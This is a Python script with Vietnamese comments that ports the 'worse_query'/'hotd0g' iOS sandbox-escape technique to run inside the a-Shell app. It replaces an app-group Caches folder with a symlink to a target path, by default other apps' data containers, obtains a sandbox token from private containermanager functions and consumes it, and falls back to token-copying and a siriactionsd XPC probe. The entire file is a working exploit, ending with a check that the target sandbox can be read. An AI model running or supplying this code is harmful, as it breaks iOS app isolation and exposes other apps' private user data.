#!/usr/bin/env python3
# wqfiles_port.py — port worse_query/hotd0g từ WQFiles sang Python, chạy trong a-Shell
import ctypes, os, sys, shutil, subprocess

def sysctl_str(name):
    libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
    libc.sysctlbyname.argtypes = [ctypes.c_char_p, ctypes.c_void_p, ctypes.POINTER(ctypes.c_size_t), ctypes.c_void_p, ctypes.c_size_t]
    size = ctypes.c_size_t(0)
    libc.sysctlbyname(name.encode(), None, ctypes.byref(size), None, 0)
    buf = ctypes.create_string_buffer(size.value)
    libc.sysctlbyname(name.encode(), buf, ctypes.byref(size), None, 0)
    return buf.value.decode(errors="ignore")

def dlopen_first(candidates, name):
    errors = []
    for p in candidates:
        try:
            lib = ctypes.CDLL(p)
            print(f"[+] Đã nạp {name}: {p}")
            return lib, p
        except OSError as e:
            errors.append(f"  {p}: {e}")
    print(f"[!] Không nạp được {name}. Đã thử:")
    for e in errors: print(e)
    raise RuntimeError(f"dlopen failed: {name}")

def main():
    target = sys.argv[1] if len(sys.argv) > 1 else "/private/var/mobile/Containers/Data/Application"
    print("=== WQFiles port (worse_query/hotd0g) ===")
    print(f"target: {target}")
    print(f"pid:    {os.getpid()}")
    try:
        print(f"iOS:    {sysctl_str('kern.osproductversion')} build {sysctl_str('kern.osversion')} {sysctl_str('hw.machine')}")
    except Exception as e:
        print(f"[!] sysctl lỗi: {e}")

    cm, _ = dlopen_first([
        "/usr/lib/system/libsystem_containermanager.dylib",
        "/usr/lib/libsystem_containermanager.dylib",
        "libsystem_containermanager.dylib",
    ], "libsystem_containermanager")

    sb, _ = dlopen_first([
        "/usr/lib/system/libsystem_sandbox.dylib",
        "/usr/lib/libsystem_sandbox.dylib",
        "libsystem_sandbox.dylib",
    ], "libsystem_sandbox")

    cf, _ = dlopen_first([
        "/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation",
    ], "CoreFoundation")

    objc, _ = dlopen_first([
        "/usr/lib/libobjc.A.dylib",
    ], "libobjc")

    # 1. Dò symbol
    print("\n[*] Dò symbol trong libsystem_containermanager:")
    candidates = [
        "container_query_create", "container_query_set_class",
        "container_query_set_group_identifiers", "container_query_set_part",
        "container_query_set_part_identifier", "container_query_set_part_with_identifier",
        "container_query_set_identifier", "container_query_set_path",
        "container_query_get_single_result", "container_query_free",
        "container_query_result_get_sandbox_token", "container_query_result_get_token",
        "container_query_result_get_sandbox_extension", "container_copy_sandbox_token",
        "container_query_result_get_container", "container_query_result_get_path",
        "container_query_result_get_identifier", "container_query_result_get_error",
        "container_copy_path", "container_get_path",
    ]
    avail = {}
    for name in candidates:
        try:
            getattr(cm, name)
            avail[name] = True
            print(f"  YES {name}")
        except AttributeError:
            avail[name] = False
            print(f"  NO  {name}")

    # 2. Prototype cơ bản
    cm.container_query_create.restype = ctypes.c_void_p
    cm.container_query_create.argtypes = []
    cm.container_query_set_class.restype = None
    cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint]
    cm.container_query_set_group_identifiers.restype = None
    cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    cm.container_query_get_single_result.restype = ctypes.c_void_p
    cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    cm.container_query_free.restype = None
    cm.container_query_free.argtypes = [ctypes.c_void_p]
    if avail.get("container_query_set_part"):
        cm.container_query_set_part.restype = None
        cm.container_query_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint]
    sb.sandbox_extension_consume.restype = ctypes.c_int64
    sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]

    # 3. Objective-C/Foundation helpers
    kCFStringEncodingUTF8 = 0x08000100
    cf.CFStringCreateWithCString.restype = ctypes.c_void_p
    cf.CFStringCreateWithCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32]
    cf.CFRelease.restype = None
    cf.CFRelease.argtypes = [ctypes.c_void_p]

    objc.objc_getClass.restype = ctypes.c_void_p
    objc.objc_getClass.argtypes = [ctypes.c_char_p]
    objc.sel_registerName.restype = ctypes.c_void_p
    objc.sel_registerName.argtypes = [ctypes.c_char_p]

    def objc_msgSend_ptr(restype, argtypes):
        return ctypes.CFUNCTYPE(restype, *argtypes)(objc.objc_msgSend)

    msg_dm = objc_msgSend_ptr(ctypes.c_void_p, [ctypes.c_void_p, ctypes.c_void_p])
    msg_c  = objc_msgSend_ptr(ctypes.c_void_p, [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p])
    msg_p  = objc_msgSend_ptr(ctypes.c_void_p, [ctypes.c_void_p, ctypes.c_void_p])
    msg_u  = objc_msgSend_ptr(ctypes.c_char_p, [ctypes.c_void_p, ctypes.c_void_p])

    def nsstring(s):
        return cf.CFStringCreateWithCString(None, s.encode(), kCFStringEncodingUTF8)

    def nsarray_one(obj):
        cls = objc.objc_getClass(b"NSArray")
        sel = objc.sel_registerName(b"arrayWithObject:")
        return msg_c(cls, sel, obj)

    def group_container_via_foundation(group_id):
        try:
            cls = objc.objc_getClass(b"NSFileManager")
            fm = msg_dm(cls, objc.sel_registerName(b"defaultManager"))
            cfstr = nsstring(group_id)
            url = msg_c(fm, objc.sel_registerName(b"containerURLForSecurityApplicationGroupIdentifier:"), cfstr)
            if not url:
                return None
            nsstr = msg_p(url, objc.sel_registerName(b"path"))
            cpath = msg_u(nsstr, objc.sel_registerName(b"UTF8String"))
            return cpath.decode() if cpath else None
        except Exception as e:
            print(f"[!] Foundation lỗi: {e}")
            return None

    # 4. Tìm App Group
    candidates_group = [
        os.environ.get("WQFILES_GROUP"),
        "group.AsheKube.a-Shell",
        "group.AsheKube.app.a-Shell",
        "group.app.a-Shell",
        "group.a-Shell",
    ]
    group_id = group_container = None
    for gid in [c for c in candidates_group if c]:
        p = group_container_via_foundation(gid)
        print(f"[*] thử group {gid}: {p}")
        if p:
            group_id, group_container = gid, p
            break
    if not group_container:
        print("[!] Không lấy được App Group container qua Foundation")
        sys.exit(3)
    print(f"[+] group_id: {group_id}\n[+] group_container: {group_container}")

    # 5. Thử worse_query nếu symbol có
    if avail.get("container_query_set_part") and avail.get("container_query_result_get_sandbox_token"):
        caches = os.path.join(group_container, "Library", "Caches")
        print(f"[*] worse_query caches: {caches}")
        try:
            if os.path.islink(caches) or os.path.exists(caches):
                if os.path.isdir(caches) and not os.path.islink(caches):
                    shutil.rmtree(caches)
                else:
                    os.unlink(caches)
            os.symlink(target, caches)
            print(f"[+] symlink: {caches} -> {target}")
        except Exception as e:
            print(f"[!] Không thay được Library/Caches: {e}")
            sys.exit(4)
        query = cm.container_query_create()
        try:
            cf_group = nsstring(group_id)
            arr = nsarray_one(cf_group)
            cm.container_query_set_class(query, 7)
            cm.container_query_set_group_identifiers(query, arr)
            cm.container_query_set_part(query, 3)
            result = cm.container_query_get_single_result(query)
            if not result:
                print("[!] container_query_get_single_result() = NULL")
                sys.exit(6)
            cm.container_query_result_get_sandbox_token.restype = ctypes.c_char_p
            cm.container_query_result_get_sandbox_token.argtypes = [ctypes.c_void_p]
            token = cm.container_query_result_get_sandbox_token(result)
            if not token:
                print("[!] Không lấy được token")
                sys.exit(7)
            print(f"[+] token: {token[:40]!r}...")
            handle = sb.sandbox_extension_consume(token)
            print(f"[+] handle: {handle}")
            if handle < 0:
                print("[!] sandbox_extension_consume thất bại")
                sys.exit(8)
        finally:
            cm.container_query_free(query)
    else:
        print("[!] worse_query symbol không đủ trên iOS này — thử fallback")

        # 6. Thử query không set_part
        query = cm.container_query_create()
        try:
            cf_group = nsstring(group_id)
            arr = nsarray_one(cf_group)
            cm.container_query_set_class(query, 7)
            cm.container_query_set_group_identifiers(query, arr)
            result = cm.container_query_get_single_result(query)
            print(f"[*] query không set_part result: {result}")
            if result:
                for getter in ["container_query_result_get_path", "container_query_result_get_identifier", "container_query_result_get_sandbox_token", "container_query_result_get_token", "container_query_result_get_container"]:
                    if avail.get(getter):
                        fn = getattr(cm, getter)
                        fn.restype = ctypes.c_char_p if "path" in getter or "identifier" in getter or "token" in getter else ctypes.c_void_p
                        fn.argtypes = [ctypes.c_void_p]
                        try:
                            v = fn(result)
                            print(f"    {getter} => {v}")
                        except Exception as e:
                            print(f"    {getter} lỗi: {e}")
        finally:
            cm.container_query_free(query)

        # 7. Thử container_copy_sandbox_token trên symlink nếu có
        if avail.get("container_copy_sandbox_token"):
            print("[*] thử container_copy_sandbox_token trên symlink")
            tmpdir = os.path.join(os.path.expanduser("~"), "Documents")
            link = os.path.join(tmpdir, ".wq_link_test")
            try:
                if os.path.lexists(link): os.unlink(link)
                os.symlink(target, link)
                fn = cm.container_copy_sandbox_token
                fn.restype = ctypes.c_char_p
                fn.argtypes = [ctypes.c_char_p]
                token = fn(link.encode())
                print(f"    token => {token}")
                if token:
                    handle = sb.sandbox_extension_consume(token)
                    print(f"    handle => {handle}")
            except Exception as e:
                print(f"    lỗi: {e}")
            finally:
                try: os.unlink(link)
                except: pass

        # 8. Kiểm tra XPC siriactionsd (bước đệm hotd0g)
        try:
            xpc = ctypes.CDLL("/usr/lib/system/libxpc.dylib")
            xpc.xpc_connection_create_mach_service.restype = ctypes.c_void_p
            xpc.xpc_connection_create_mach_service.argtypes = [ctypes.c_char_p, ctypes.c_void_p, ctypes.c_uint64]
            conn = xpc.xpc_connection_create_mach_service(b"com.apple.siriactionsd", None, 0)
            print(f"[*] XPC siriactionsd conn: {conn}")
            if conn:
                xpc.xpc_connection_resume.restype = None
                xpc.xpc_connection_resume.argtypes = [ctypes.c_void_p]
                xpc.xpc_connection_resume(conn)
                print("[*] đã resume XPC siriactionsd (chưa gửi message)")
        except Exception as e:
            print(f"[!] XPC lỗi: {e}")

    # 9. Kiểm tra đọc ghi thực tế
    print(f"\n[*] Kiểm tra truy cập: {target}")
    if not os.path.exists(target):
        print("[!] Đường dẫn không tồn tại")
        sys.exit(9)
    try:
        if os.path.isdir(target):
            items = os.listdir(target)
            print(f"[+] liệt kê được {len(items)} mục: {items[:5]}")
        else:
            with open(target, "rb") as f:
                print(f"[+] đọc được {len(f.read(64))} bytes")
    except PermissionError as e:
        print(f"[!] Vẫn bị từ chối đọc: {e}")
        sys.exit(10)
    print("\n[+] XONG: truy cập được sandbox mục tiêu")

if __name__ == "__main__":
    main()
